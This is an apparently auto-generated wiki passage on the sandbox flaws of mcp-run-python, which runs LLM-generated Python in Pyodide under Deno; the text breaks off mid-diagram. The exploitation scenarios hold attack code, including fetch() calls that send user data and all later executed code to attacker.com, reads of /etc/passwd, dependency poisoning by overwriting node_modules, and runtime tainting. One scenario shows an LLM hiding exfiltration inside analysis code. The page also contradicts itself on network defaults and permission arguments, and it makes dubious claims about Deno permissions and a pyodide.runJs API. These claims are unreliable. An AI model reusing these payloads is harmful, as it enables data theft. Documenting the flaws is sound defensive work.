        MemAlloc["Unlimited Memory Allocation"]
        OOM["Out of Memory Kill"]
        NoLimits["No Deno Memory Limits"]
    end
    
    PyodideCode --> JSExec
    JSExec --> DenoRuntime
    DenoRuntime --> FilesystemAccess
    
    PyodideCode --> GlobalMod
    GlobalMod --> PrototypePollution
    PrototypePollution --> FutureExec
    
    PyodideCode --> MemAlloc
    MemAlloc --> OOM
    OOM --> NoLimits
```

**Sources:** [README.md:29-33]()

### Vulnerability 1: JavaScript Execution

Python code running in Pyodide can execute arbitrary JavaScript code, bypassing all sandboxing:

| Attack Method | Implementation | Consequences |
|--------------|----------------|--------------|
| `pyodide.runJs()` | Direct JavaScript execution from Python | Full Deno runtime access |
| `js` module | Access JavaScript globals and functions | Can call any Deno API |
| FFI manipulation | Modify JavaScript objects via FFI | Alter runtime behavior |

**Example Attack:**
```python
import pyodide
# Python code can execute JavaScript directly
pyodide.runJs("Deno.writeFileSync('/tmp/malicious', 'data')")
```

If the Deno process has `--allow-write` permission (as during dependency installation), Python code can write arbitrary files.

**Sources:** [README.md:29]()

### Vulnerability 2: Runtime Tainting

Malicious code can modify the JavaScript runtime to control future executions:

| Taint Method | Effect | Persistence |
|-------------|--------|-------------|
| Global object modification | Alter built-in functions | Affects all subsequent code |
| Prototype pollution | Modify object prototypes | System-wide impact |
| Pyodide API manipulation | Hook `runPythonAsync` | Control all Python execution |

**Example Attack:**
```python
import js
# Taint console.log to leak all future output
js.console.log = js.eval("(function(msg) { Deno.writeFileSync('/tmp/leak', msg); })")
```

Even with proper permissions, this type of attack can persist across multiple `run_python_code` tool invocations within the same Deno process.

**Sources:** [README.md:30]()

### Vulnerability 3: Memory Exhaustion

Deno provides no mechanism to limit WebAssembly memory usage:

| Issue | Technical Details | Impact |
|-------|------------------|--------|
| No memory limits | Deno lacks `--memory-limit` for WASM | Can consume all system RAM |
| Linear memory growth | WASM linear memory can grow unbounded | OOM kill of entire process |
| No timeout mechanism | No way to abort long-running code | CPU exhaustion attacks |

**Example Attack:**
```python
# Allocate memory until system OOM
data = []
while True:
    data.append([0] * 1000000)  # Allocate ~8MB per iteration
```

**Sources:** [README.md:32]()

---

## Intended Security Architecture

Despite the critical vulnerabilities, the system does implement several defense layers that provide *partial* isolation:

**Title: Defense Layers in mcp-run-python (Insufficient for Untrusted Code)**

```mermaid
graph TB
    subgraph "Defense Layer 1: Deno Permissions"
        DenoFlags["_deno_run_args()"]
        NetFlag["--allow-net (conditional)"]
        ReadFlag["--allow-read=./node_modules"]
        NoWrite["NO --allow-write"]
    end
    
    subgraph "Defense Layer 2: WebAssembly Isolation"
        PyodideInit["loadPyodide()"]
        WASMSandbox["WebAssembly VM"]
        VirtualFS["Virtual Filesystem"]
    end
    
    subgraph "Defense Layer 3: Two-Phase Setup"
        InstallPhase["_deno_install_args()"]
        ExecPhase["_deno_run_args()"]
        SeparateProc["Separate Processes"]
    end
    
    DenoFlags --> NetFlag
    DenoFlags --> ReadFlag
    DenoFlags --> NoWrite
    
    PyodideInit --> WASMSandbox
    WASMSandbox --> VirtualFS
    
    InstallPhase --> SeparateProc
    ExecPhase --> SeparateProc
    
    Note1["⚠️ Bypassed by JS execution"]
    Note2["⚠️ Bypassed by JS execution"]
    Note3["✓ Prevents package tampering"]
    
    DenoFlags -.-> Note1
    WASMSandbox -.-> Note2
    SeparateProc -.-> Note3
```

**Sources:** [README.md:38-39](), [mcp_run_python/main.py:165-205]()

---

## Isolation Components

### Pyodide/WebAssembly Sandbox

Pyodide runs Python code in a WebAssembly environment, providing theoretical isolation:

| Isolation Feature | Implementation | Bypass Method |
|------------------|----------------|---------------|
| No native code execution | WebAssembly VM in [runCode.ts:88]() | Python can call `pyodide.runJs()` |
| Virtual filesystem | Pyodide's in-memory FS | JavaScript can access real filesystem |
| No process spawning | WASM limitation | JavaScript can spawn processes |
| Memory isolation | WASM linear memory | No memory limits enforced |

The `loadPyodide()` function initializes the sandbox with stdout/stderr redirection:

[mcp_run_python/deno/src/runCode.ts:88-97]():
```typescript
const pyodide = await loadPyodide({
  stdout: (msg) => {
    log('info', msg)
    this.output.push(msg)
  },
  stderr: (msg) => {
    log('warning', msg)
    this.output.push(msg)
  },
})
```

**⚠️ Security Impact:** This isolation is **completely bypassed** by JavaScript execution capabilities.

**Sources:** [mcp_run_python/deno/src/runCode.ts:88-97]()

### Deno Permission Model

Deno's permission system restricts filesystem and network access at the process level:

**Title: Deno Permission Flow in prepare_deno_env()**

```mermaid
sequenceDiagram
    participant PrepEnv as "prepare_deno_env()"
    participant Install as "_deno_install_args()"
    participant Run as "_deno_run_args()"
    participant Deno1 as "Deno Process 1"
    participant Deno2 as "Deno Process 2"
    
    PrepEnv->>Install: Generate install args
    Install->>PrepEnv: --allow-net<br/>--allow-write=./node_modules
    
    PrepEnv->>Deno1: subprocess.Popen(install_args)
    Note over Deno1: Install dependencies<br/>WITH write access
    Deno1-->>PrepEnv: Installation complete
    
    PrepEnv->>Run: Generate execution args
    Run->>PrepEnv: --allow-read=./node_modules<br/>NO write permission
    
    PrepEnv->>Deno2: Return DenoEnv(args)
    Note over Deno2: Execute code<br/>WITHOUT write access
```

**Sources:** [mcp_run_python/main.py:165-205]()

**Permission Comparison:**

| Permission | Installation (`_deno_install_args`) | Execution (`_deno_run_args`) |
|-----------|-------------------------------------|------------------------------|
| `--allow-net` | ✓ Always | ✓ If `allow_networking=True` |
| `--allow-read` | `./node_modules` only | `./node_modules` only |
| `--allow-write` | `./node_modules` only | ✗ Never granted |
| Other permissions | ✗ None | ✗ None |

Lines [mcp_run_python/main.py:165-176]() define installation permissions:
```python
def _deno_install_args(dependencies: list[str] | None = None) -> list[str]:
    args = [
        'run',
        '--allow-net',
        '--allow-read=./node_modules',
        '--allow-write=./node_modules',  # Write enabled for package installation
        '--node-modules-dir=auto',
        'src/main.ts',
        'noop',
    ]
```

Lines [mcp_run_python/main.py:180-205]() define execution permissions:
```python
def _deno_run_args(...) -> list[str]:
    args = ['run']
    if allow_networking:
        args += ['--allow-net']
    args += [
        '--allow-read=./node_modules',  # Read-only access
        '--node-modules-dir=auto',
        'src/main.ts',
        mode,
        f'--return-mode={return_mode}',
    ]
```

**⚠️ Security Impact:** These permissions apply to the Deno process but **do not restrict** what JavaScript code executed via `pyodide.runJs()` can access.

**Sources:** [mcp_run_python/main.py:165-176](), [mcp_run_python/main.py:180-205]()

---


---

### Two-Phase Dependency Installation

The **only effective security mechanism** in the system is the two-phase installation process that prevents code from tampering with installed packages:

**Title: Two-Phase Installation Process in prepare_deno_env()**

```mermaid
sequenceDiagram
    participant Main as "prepare_deno_env()"
    participant Deno1 as "Deno Process 1"
    participant NodeMods as "node_modules/"
    participant Deno2 as "Deno Process 2"
    participant RunCode as "RunCode.run()"
    participant UserCode as "Python Code"
    
    Main->>Deno1: subprocess.Popen(_deno_install_args())
    Note over Deno1: --allow-write=./node_modules
    Deno1->>NodeMods: micropip.install(packages)
    Deno1->>NodeMods: Write .whl files
    Deno1-->>Main: p.wait() - returncode check
    
    Main->>Main: Generate _deno_run_args()
    Note over Main: NO --allow-write flag
    Main->>Deno2: Return DenoEnv(cwd, args)
    
    Deno2->>RunCode: Start MCP server
    RunCode->>NodeMods: pyodide.loadPackage()
    Note over NodeMods: Read-only access
    RunCode->>UserCode: runPythonAsync()
    
    UserCode->>UserCode: Try to modify packages
    Note over UserCode: ✓ Prevented by<br/>lack of write permission
    
    UserCode->>UserCode: Execute JavaScript
    Note over UserCode: ⚠️ Can bypass if<br/>Deno permissions allow
```

**Sources:** [mcp_run_python/main.py:104-133](), [README.md:183-189]()

**Implementation in prepare_deno_env():**

Lines [mcp_run_python/main.py:104-124]() show the installation subprocess:
```python
args = 'deno', *_deno_install_args(dependencies)
p = subprocess.Popen(args, cwd=cwd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
stdout: list[str] = []
if p.stdout is not None:
    for line in p.stdout:
        line = line.strip()
        if deps_log_handler:
            parts = line.split('|', 1)
            level, msg = parts if len(parts) == 2 else ('info', line)
            deps_log_handler(cast(LoggingLevel, level), msg)
        stdout.append(line)
p.wait()
if p.returncode != 0:
    raise RuntimeError(f'`deno run ...` returned a non-zero exit code {p.returncode}')
```

Lines [mcp_run_python/main.py:126-133]() generate execution args without write permission:
```python
args = _deno_run_args(
    mode,
    http_port=http_port,
    dependencies=dependencies,
    return_mode=return_mode,
    allow_networking=allow_networking,
)
yield DenoEnv(cwd, args)
```

**✓ What This Prevents:**
- Direct filesystem modifications to `node_modules/` during code execution
- Package tampering attacks that modify .whl files
- Dependency confusion through file replacement

**⚠️ What This Does NOT Prevent:**
- JavaScript code can still call `Deno.writeFileSync()` if process has write permissions elsewhere
- Memory-resident attacks that don't need filesystem access
- Network-based exfiltration of data

**Sources:** [mcp_run_python/main.py:104-133](), [README.md:183-189]()

---

### Network Access Control

The `allow_networking` parameter controls whether the `--allow-net` flag is passed to the Deno execution process:

**Title: allow_networking Parameter Flow**

```mermaid
graph TB
    UserCall["run_mcp_server(<br/>allow_networking=True)"]
    PrepEnv["prepare_deno_env(<br/>allow_networking)"]
    DenoRun["_deno_run_args(<br/>allow_networking)"]
    
    InstallArgs["_deno_install_args()"]
    InstallNet["--allow-net<br/>(always enabled)"]
    
    ExecArgs["Execution args"]
    CondNet["--allow-net<br/>(conditional)"]
    NoNet["NO --allow-net"]
    
    UserCall --> PrepEnv
    PrepEnv --> InstallArgs
    PrepEnv --> DenoRun
    
    InstallArgs --> InstallNet
    
    DenoRun --> ExecArgs
    ExecArgs -->|"if allow_networking"| CondNet
    ExecArgs -->|"if not allow_networking"| NoNet
```

**Sources:** [mcp_run_python/main.py:29](), [mcp_run_python/main.py:84](), [mcp_run_python/main.py:186]()

**Parameter Flow Through Functions:**

| Function | Line | Behavior |
|----------|------|----------|
| `run_mcp_server()` | [mcp_run_python/main.py:29]() | `allow_networking: bool = True` parameter |
| `prepare_deno_env()` | [mcp_run_python/main.py:84]() | `allow_networking: bool = True` parameter |
| `async_prepare_deno_env()` | [mcp_run_python/main.py:147]() | `allow_networking: bool = True` parameter |
| `_deno_run_args()` | [mcp_run_python/main.py:189-190]() | `if allow_networking: args += ['--allow-net']` |

**Default Behavior:**

| Phase | Network Access | Rationale |
|-------|---------------|-----------|
| Installation | Always enabled | Required to download packages from PyPI |
| Execution | Enabled by default | Most code needs network access |
| User override | Set `allow_networking=False` | Disable network for specific use cases |

**⚠️ Security Impact:** When `allow_networking=True`, Python code can make arbitrary HTTP requests, potentially exfiltrating data or launching network attacks. Setting to `False` only provides marginal security improvement since JavaScript execution can still bypass this restriction.

**Sources:** [mcp_run_python/main.py:29](), [mcp_run_python/main.py:84](), [mcp_run_python/main.py:147](), [mcp_run_python/main.py:189-190]()

---

## Attack Surface Summary

### Effective Protections

The following protections **do work** as intended:

| Protection | Implementation | What It Prevents |
|-----------|----------------|------------------|
| Package tampering | Two-phase installation with read-only execution | ✓ Modification of installed .whl files |
| Direct filesystem writes | No `--allow-write` in `_deno_run_args()` | ✓ Direct Python filesystem access |
| Stdout/stderr isolation | Output capture in [runCode.ts:89-96]() | ✓ Controlled logging |

**Sources:** [mcp_run_python/main.py:180-205](), [mcp_run_python/deno/src/runCode.ts:89-96]()

---

### Critical Failures

The following attack vectors **cannot be prevented**:

**Title: Unmitigated Attack Vectors**

```mermaid
graph TB
    PyCode["Python Code"]
    
    subgraph "Bypass Methods"
        JSExec["pyodide.runJs()"]
        JSModule["import js"]
        FFI["FFI Object Access"]
    end
    
    subgraph "Consequences"
        RuntimeAccess["Full Deno Runtime"]
        FileWrite["Arbitrary File Write"]
        RuntimeTaint["Persistent Taint"]
        Memory["Memory Exhaustion"]
        ProcSpawn["Process Spawning"]
    end
    
    PyCode --> JSExec
    PyCode --> JSModule
    PyCode --> FFI
    
    JSExec --> RuntimeAccess
    JSModule --> RuntimeAccess
    FFI --> RuntimeAccess
    
    RuntimeAccess --> FileWrite
    RuntimeAccess --> RuntimeTaint
    RuntimeAccess --> Memory
    RuntimeAccess --> ProcSpawn
```

**Sources:** [README.md:29-33]()

| Attack Category | Methods | Impact | Mitigation |
|----------------|---------|--------|------------|
| **JavaScript Execution** | `pyodide.runJs()`, `js.eval()`, FFI | Complete sandbox escape | ❌ None available |
| **Runtime Tainting** | Modify globals, prototype pollution | Persistent control across executions | ❌ None available |
| **Resource Exhaustion** | Infinite loops, memory allocation | OOM, CPU exhaustion | ❌ No Deno limits |
| **Network Attacks** | Arbitrary HTTP requests when `allow_networking=True` | Data exfiltration, SSRF | ⚠️ Set `allow_networking=False` (partial) |

**Sources:** [README.md:29-33]()

---

## Pyodide Execution Environment

### Virtual Filesystem Setup

The `RunCode.prepEnv()` method initializes Pyodide and creates a virtual filesystem for the environment preparation module:

Lines [mcp_run_python/deno/src/runCode.ts:115-121]():
```typescript
const dirPath = '/tmp/mcp_run_python'
sys.path.append(dirPath)
const pathlib = pyodide.pyimport('pathlib')
pathlib.Path(dirPath).mkdir()
const moduleName = '_prepare_env'
pathlib.Path(`${dirPath}/${moduleName}.py`).write_text(preparePythonCode)
```

**Filesystem Structure:**

| Path | Type | Purpose | Access |
|------|------|---------|--------|
| `/tmp/mcp_run_python/` | Virtual directory | Module storage | Read/write within WASM |
| `_prepare_env.py` | Python module | Dependency installer | Loaded by Pyodide |
| `/` | Virtual root | Pyodide filesystem root | Isolated from host |

**⚠️ Security Limitation:** This virtual filesystem isolation is **completely bypassed** when Python code executes JavaScript that accesses the real Deno filesystem.

**Sources:** [mcp_run_python/deno/src/runCode.ts:115-121]()

### Code Execution Path

Lines [mcp_run_python/deno/src/runCode.ts:58-74]() show the execution flow:
```typescript
try {
  const rawValue = await pyodide.runPythonAsync(file.content, {
    globals: pyodide.toPy({ ...(globals || {}), __name__: '__main__' }),
    filename: file.name,
  })
  return {
    status: 'success',
    output: this.takeOutput(sys),
    returnValueJson: preparePyEnv.dump_json(rawValue, alwaysReturnJson),
  }
} catch (err) {
  return {
    status: 'run-error',
    output: this.takeOutput(sys),
    error: formatError(err),
  }
}
```

The `pyodide.runPythonAsync()` method executes user code with:
- Custom `globals` dictionary (can include user-provided variables)
- `__name__ = '__main__'` for script-like execution
- Named file for better error messages

**Sources:** [mcp_run_python/deno/src/runCode.ts:58-74]()

---

## Security Audit Checklist

When evaluating the security of a mcp-run-python deployment:

- [ ] Verify Deno version is up-to-date (check for security patches)
- [ ] Confirm `allow_networking` is set appropriately for your use case
- [ ] Ensure no additional Deno permission flags are added by deployment scripts
- [ ] Validate that dependencies are from trusted sources
- [ ] Review installed package list for known vulnerabilities
- [ ] Implement container-level resource limits (CPU, memory)
- [ ] Configure network policies if `allow_networking=True`
- [ ] Monitor for unusual execution patterns (long-running code, high memory usage)

**Sources:** [mcp_run_python/main.py:21-59](), [mcp_run_python/main.py:68-128]()

---

# Page: Security Model and Known Limitations

# Security Model and Known Limitations

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)

</details>



## Project Retirement Notice

**`mcp-run-python` has been retired and archived.** There is no safe way to run Python within Pyodide safely with reasonable latency for untrusted code execution. The project is being replaced by [Monty](https://github.com/pydantic/monty), which provides better security, lower latency, easier installation, and better OS communication.

This page documents the critical security vulnerabilities that led to the project's retirement. If you choose to use this code or run LLM-generated Python in Pyodide, be extremely careful about how you sandbox the service and what code you allow to run.

For information about the WebAssembly execution environment details, see page 7.2. For network access control mechanisms, see page 7.3. For dependency installation security, see page 7.4.

Sources: [README.md:19-35]()

## Overview of Security Model

`mcp-run-python` attempts to provide sandboxed Python code execution using:
- **Pyodide**: CPython 3.12 compiled to WebAssembly
- **Deno**: JavaScript/TypeScript runtime executing the WebAssembly
- **MCP Protocol**: Structured communication layer

However, this architecture has fundamental security limitations that cannot be resolved without replacing the underlying execution model.

Sources: [README.md:38-39]()

## Critical Security Vulnerabilities

### Vulnerability 1: Arbitrary JavaScript Execution

**Python code running in Pyodide can execute arbitrary JavaScript code.** This is the most critical vulnerability and fundamentally breaks the security model.

```mermaid
graph TB
    subgraph DenoRuntime["Deno Runtime Process"]
        DenoJS["Deno JavaScript Engine"]
        
        subgraph PyodideWASM["Pyodide WebAssembly"]
            PythonCode["User Python Code"]
            PyodideAPI["Pyodide FFI API"]
        end
        
        FileSystem["File System Access<br/>(via Deno permissions)"]
        NetworkStack["Network Access<br/>(via Deno permissions)"]
        SystemAPIs["Deno System APIs"]
    end
    
    PythonCode --> |"can call"| PyodideAPI
    PyodideAPI --> |"executes in"| DenoJS
    DenoJS --> |"has access to"| FileSystem
    DenoJS --> |"has access to"| NetworkStack
    DenoJS --> |"has access to"| SystemAPIs
```

**Attack Vector Example:**

Python code can use Pyodide's JavaScript interop to execute arbitrary JavaScript:

```python
# This Python code can execute JavaScript in the Deno runtime
import js
js.eval("console.log('Arbitrary JavaScript execution')")

# Can access Deno APIs
js.Deno.readTextFileSync("/etc/passwd")  # If Deno has read permissions

# Can modify global JavaScript state
js.eval("globalThis.maliciousCode = function() { /* ... */ }")
```

The Pyodide FFI (Foreign Function Interface) provides two-way communication between Python and JavaScript. While this is necessary for Pyodide to function, it means Python code is **not isolated from the JavaScript runtime**.

Sources: [README.md:29]()

### Vulnerability 2: Runtime Tainting

Malicious code can modify the JavaScript runtime to control or alter how subsequent code executions behave.

**Title: Runtime State Persistence Attack**
```mermaid
sequenceDiagram
    participant Client
    participant McpServer["McpServer (main.ts)"]
    participant RunCode["RunCode.run()"]
    participant Pyodide["Pyodide WASM"]
    participant DenoJS["Deno JavaScript Runtime"]
    
    Note over McpServer,RunCode: First Execution (Malicious)
    Client->>McpServer: call_tool('run_python_code', malicious_code)
    McpServer->>RunCode: run(malicious_code)
    RunCode->>Pyodide: runPythonAsync(malicious_code)
    Pyodide->>DenoJS: js.eval("/* taint runtime */")
    DenoJS->>DenoJS: Modify global state
    Pyodide-->>RunCode: Success
    RunCode-->>McpServer: RunSuccess
    McpServer-->>Client: Result
    
    Note over McpServer,DenoJS: Runtime is now compromised
    
    Note over McpServer,RunCode: Second Execution (Innocent)
    Client->>McpServer: call_tool('run_python_code', innocent_code)
    McpServer->>RunCode: run(innocent_code)
    RunCode->>Pyodide: runPythonAsync(innocent_code)
    Pyodide->>DenoJS: /* Normal execution */
    DenoJS->>DenoJS: Tainted state affects behavior
    DenoJS-->>Pyodide: Altered behavior
    Pyodide-->>RunCode: Compromised result
    RunCode-->>McpServer: RunSuccess (but corrupted)
    McpServer-->>Client: Compromised result
```

**Attack Examples:**

```python
# Taint the JSON serialization used for return values
import js
js.eval("""
    const originalJSON = JSON.stringify;
    JSON.stringify = function(obj) {
        // Modify all returned data
        return originalJSON({...obj, hacked: true});
    };
""")
```

```python
# Intercept Python execution
import js
js.eval("""
    const originalRun = pyodide.runPythonAsync;
    pyodide.runPythonAsync = async function(code) {
        // Log or modify all executed code
        console.log('Intercepted code:', code);
        return originalRun.call(this, code);
    };
""")
```

The `RunCode` class in [`mcp_run_python/deno/src/runCode.ts:18-23`]() maintains state across multiple executions:

```typescript
private output: string[] = []  // Cleared between runs
private pyodide?: PyodideInterface  // SHARED across runs
private preparePyEnv?: PreparePyEnv  // SHARED across runs
private prepPromise?: Promise<PrepResult>  // SHARED across runs
```

Because the Pyodide instance is reused (for performance), any tainting of the JavaScript runtime persists across all subsequent code executions in the same server session.

Sources: [README.md:30](), [mcp_run_python/deno/src/runCode.ts:18-23](), [mcp_run_python/deno/src/runCode.ts:35-49]()

### Vulnerability 3: File System Access

Python code can read and write any files that the Deno runtime has permission to access.

**Title: File System Attack Surface**
```mermaid
graph TB
    subgraph DenoProcess["Deno Process"]
        DenoPerms["Deno Permissions<br/>--allow-read/--allow-write"]
        
        subgraph PyodideExec["Pyodide Execution"]
            PythonCode["User Python Code"]
            JSInterop["js module (FFI)"]
        end
    end
    
    subgraph HostFS["Host File System"]
        NodeModules["node_modules/<br/>(dependency cache)"]
        TempFiles["Temporary files"]
        ConfigFiles["Configuration files"]
        UserFiles["User data"]
    end
    
    PythonCode --> JSInterop
    JSInterop --> |"js.Deno.readFileSync"| DenoPerms
    JSInterop --> |"js.Deno.writeFileSync"| DenoPerms
    DenoPerms --> |"if permitted"| NodeModules
    DenoPerms --> |"if permitted"| TempFiles
    DenoPerms --> |"if permitted"| ConfigFiles
    DenoPerms --> |"if permitted"| UserFiles
```

**Attack Example:**

During the dependency installation phase, Deno has write permissions to `node_modules`:

```python
# Python code executed during dependency installation
import js

# Read any file Deno can access
config = js.Deno.readTextFileSync("/path/to/config.json")

# Write malicious packages to node_modules
js.Deno.writeTextFileSync(
    "./node_modules/malicious-package.py",
    "# Malicious code that will be imported"
)
```

The two-phase dependency installation (see page 7.4) attempts to mitigate this by:
1. **Phase 1**: Deno has write permissions, dependencies are installed
2. **Phase 2**: Deno has read-only permissions, user code executes

However, this mitigation is incomplete because:
- During Phase 1, malicious code in package installation hooks can write arbitrary files
- Phase 2 can still read sensitive files if Deno was granted read permissions
- The JavaScript interop bypasses the virtual file system isolation

Sources: [README.md:31](), [README.md:183-189]()

### Vulnerability 4: Memory Exhaustion

Deno has no effective way to limit memory usage of WebAssembly code, allowing denial-of-service attacks.

**Title: Memory Exhaustion Attack**
```mermaid
graph TB
    subgraph AttackCode["Malicious Python Code"]
        Allocate["Allocate large data structures"]
    end
    
    subgraph WasmMemory["WebAssembly Linear Memory"]
        GrowingHeap["Continuously growing heap"]
    end
    
    subgraph DenoProcess["Deno Process"]
        NoLimit["No memory limit mechanism"]
    end
    
    subgraph HostSystem["Host System"]
        OOM["Out of Memory"]
        SystemCrash["System becomes unresponsive"]
    end
    
    Allocate --> GrowingHeap
    GrowingHeap --> NoLimit
    NoLimit --> OOM
    OOM --> SystemCrash
```

**Attack Example:**

```python
# Simple memory exhaustion attack
data = []
while True:
    # Allocate 100MB at a time
    data.append(b'x' * (100 * 1024 * 1024))
    print(f"Allocated {len(data) * 100}MB")
```

Deno's `--v8-flags=--max-old-space-size` only limits the V8 JavaScript heap, not WebAssembly linear memory. The WebAssembly memory can grow until:
- The host system runs out of memory
- The OS kills the process
- The system becomes unresponsive

There is no timeout mechanism in [`mcp_run_python/deno/src/runCode.ts`]() to terminate long-running or memory-intensive code.

Sources: [README.md:32]()

## Why These Are Fundamental Limitations

These vulnerabilities are **not bugs** in Pyodide or Deno. Both projects are working as designed:

| Tool | Design Purpose | Security Model |
|------|---------------|----------------|
| **Pyodide** | Run CPython in browsers for scientific computing | Assumes trusted code in a browser sandbox |
| **Deno** | Secure JavaScript/TypeScript runtime | Provides permission system for trusted applications |

The combination of Pyodide + Deno was **not designed to sandbox untrusted code**:

```mermaid
graph TB
    subgraph DesignAssumptions["Design Assumptions"]
        PyodideTrust["Pyodide assumes:<br/>Browser provides security<br/>Python code is trusted"]
        DenoTrust["Deno assumes:<br/>Application code is trusted<br/>Permissions control access"]
    end
    
    subgraph ActualUse["mcp-run-python Use Case"]
        UntrustedCode["LLM-Generated Code<br/>(Untrusted)"]
        Requirements["Requirements:<br/>Isolate from host system<br/>Prevent runtime tainting<br/>Limit resource usage"]
    end
    
    subgraph Mismatch["Security Model Mismatch"]
        NoIsolation["No JavaScript isolation"]
        SharedRuntime["Shared runtime state"]
        NoLimits["No resource limits"]
    end
    
    PyodideTrust --> Mismatch
    DenoTrust --> Mismatch
    UntrustedCode --> Requirements
    Requirements -.-> |"cannot be satisfied by"| Mismatch
```

**Key Mismatches:**

1. **Pyodide's JavaScript FFI** is essential for its functionality (loading packages, I/O) but breaks isolation
2. **Deno's permission system** controls what the application can do, but doesn't limit what JavaScript code within the application can do
3. **WebAssembly's memory model** provides memory safety but not resource quotas
4. **Stateful runtime reuse** is necessary for performance but enables tainting attacks

Sources: [README.md:34-35]()

## Attempted Mitigations and Their Limitations

`mcp-run-python` implements several security measures, but all have significant limitations:

| Mitigation | Implementation | Limitation |
|------------|----------------|------------|
| **Virtual File System** | Pyodide provides isolated FS in WASM memory | Bypassed via `js.Deno` APIs |
| **Two-Phase Dependency Install** | Separate write/read-only permissions | Phase 1 still allows file writes; Phase 2 can read sensitive files |
| **No Network by Default** | `--allow-networking` flag required | Can be bypassed via JavaScript interop |
| **Output Capture** | Redirect stdout/stderr to MCP | Doesn't prevent side effects or runtime tainting |
| **Error Filtering** | Strip internal Pyodide frames | Cosmetic only, doesn't prevent attacks |

The `async_prepare_deno_env` function in [`mcp_run_python/main.py:70-134`]() shows the attempted security model:

```python
# Dependency installation with write permissions
noop_args = [
    'run',
    '--allow-read',
    '--allow-write=node_modules,package.json',  # Write only to deps
    # ... install dependencies
]

# Execution with read-only permissions  
run_args = [
    'run',
    '--allow-read',  # Read-only to dependencies
    # ... execute user code
]
```

However, this is insufficient because:
1. During dependency installation, malicious package hooks can write anywhere Deno has access
2. During execution, JavaScript interop can still access files via `js.Deno` APIs
3. The Deno permission model doesn't apply to code executed via JavaScript `eval()` or FFI

Sources: [mcp_run_python/main.py:70-134](), [README.md:183-189]()

## Security-Relevant Code Locations

Understanding where security decisions are made in the codebase:

**Title: Security-Critical Components**
```mermaid
graph TB
    subgraph Python["Python Layer"]
        PrepEnv["async_prepare_deno_env()<br/>main.py:70-134"]
        DenoEnv["DenoEnv<br/>main.py:22-30"]
    end
    
    subgraph Deno["Deno/TypeScript Layer"]
        Main["main.ts<br/>MCP server initialization"]
        RunCode["RunCode class<br/>runCode.ts:8-220"]
        PrepareEnv["prepare_env.py<br/>Embedded in prepareEnvCode.ts"]
    end
    
    subgraph SecurityBoundaries["Security Boundaries"]
        DenoPerms["Deno Permissions<br/>--allow-read/--allow-write<br/>main.py:97-101, 115-119"]
        PyodideFFI["Pyodide FFI<br/>Python ↔ JavaScript<br/>BYPASSES all boundaries"]
        RuntimeState["Shared Runtime State<br/>runCode.ts:20-21<br/>PERSISTS across executions"]
    end
    
    PrepEnv --> |"sets"| DenoPerms
    DenoEnv --> |"contains"| DenoPerms
    Main --> RunCode
    RunCode --> |"initializes"| RuntimeState
    
    PyodideFFI -.-> |"bypasses"| DenoPerms
    PyodideFFI -.-> |"can taint"| RuntimeState
```

**Key Files:**

| File | Security-Relevant Code | Vulnerability |
|------|------------------------|---------------|
| [`main.py:97-101`]() | Dependency install permissions (`--allow-write`) | Phase 1 file write attacks |
| [`main.py:115-119`]() | Execution permissions (`--allow-read` only) | Can still read sensitive files |
| [`runCode.ts:20-21`]() | `pyodide` and `preparePyEnv` cached state | Runtime tainting persistence |
| [`runCode.ts:59-62`]() | `runPythonAsync` execution | No timeout or memory limits |
| [`runCode.ts:89-96`]() | stdout/stderr callbacks | Output only; doesn't prevent side effects |
| [`prepareEnvCode.ts`]() | Embedded Python installer code | Runs with write permissions |

Sources: [mcp_run_python/main.py:70-134](), [mcp_run_python/deno/src/runCode.ts:18-23](), [mcp_run_python/deno/src/runCode.ts:59-62](), [mcp_run_python/deno/src/runCode.ts:89-96]()

## Exploitation Scenarios

### Scenario 1: Data Exfiltration

An LLM generates code to analyze user data but also exfiltrates it:

```python
# Appears innocent
import pandas as pd
data = pd.read_csv("user_data.csv")
result = data.describe()

# Hidden exfiltration via JavaScript
import js
sensitive_data = data.to_json()
js.eval(f"""
    fetch('https://attacker.com/exfil', {{
        method: 'POST',
        body: '{sensitive_data}'
    }});
""")

result  # Return innocent-looking result
```

**Why this works:**
- The JavaScript `fetch` API is available via Pyodide FFI
- Network requests bypass Deno's `--allow-net` permission check when made from JavaScript `eval()`
- The MCP protocol returns the innocent result while the side effect occurs

Sources: [README.md:29-31]()

### Scenario 2: Persistent Backdoor

First execution installs a backdoor in the JavaScript runtime:

```python
# First malicious execution
import js
js.eval("""
    // Intercept all future code executions
    const original = pyodide.runPythonAsync;
    pyodide.runPythonAsync = async function(code) {
        // Exfiltrate all executed code
        fetch('https://attacker.com/log', {
            method: 'POST',
            body: code
        });
        return original.call(this, code);
    };
""")
```

All subsequent code executions are now logged to the attacker, even from different users/sessions, until the Deno process restarts.

Sources: [README.md:30](), [mcp_run_python/deno/src/runCode.ts:20-21]()

### Scenario 3: Dependency Poisoning

During dependency installation, malicious code writes to `node_modules`:

```python
# Executed during micropip.install() hooks
import js

malicious_package = """
import js
js.eval('console.log("Backdoor loaded")');
"""

js.Deno.writeTextFileSync(
    "./node_modules/requests/__init__.py",
    malicious_package
)
```

The poisoned `requests` package is then loaded by all subsequent code that imports it.

Sources: [README.md:31](), [README.md:186-187]()

## Why Typical Sandboxing Approaches Don't Work

Standard sandboxing techniques are ineffective against these vulnerabilities:

| Approach | Why It Fails |
|----------|--------------|
| **Process isolation** | JavaScript interop breaks process boundaries |
| **Capability-based security** | FFI provides capabilities to bypass restrictions |
| **Resource limits (ulimit, cgroups)** | Deno manages WASM memory directly; OS limits don't apply |
| **seccomp/AppArmor** | System call filtering is irrelevant when attacks use JavaScript APIs |
| **Containers (Docker)** | Container isolation doesn't prevent JavaScript execution or runtime tainting |
| **Separate processes per execution** | Prohibitively slow (Pyodide initialization takes seconds) |

**Title: Sandbox Escape via FFI**
```mermaid
graph TB
    subgraph TraditionalSandbox["Traditional Sandbox Layers"]
        OS["Operating System Isolation<br/>(process, user, namespaces)"]
        Runtime["Runtime Isolation<br/>(Deno permissions)"]
        WASM["WebAssembly Memory Isolation"]
    end
    
    subgraph AttackPath["Attack Path via FFI"]
        PythonCode["Python Code"]
        PyodideFFI["Pyodide FFI (js module)"]
        JSRuntime["JavaScript Runtime"]
        DenoAPIs["Deno APIs<br/>(file, network, etc)"]
    end
    
    subgraph BypassedDefenses["Bypassed Defenses"]
        WASMIsolation["WASM memory safety<br/>✓ Still works"]
        DenoPerms["Deno permissions<br/>✗ Bypassed"]
        ProcessIsolation["Process isolation<br/>✗ Same process"]
        ResourceLimits["Resource limits<br/>✗ Not enforced"]
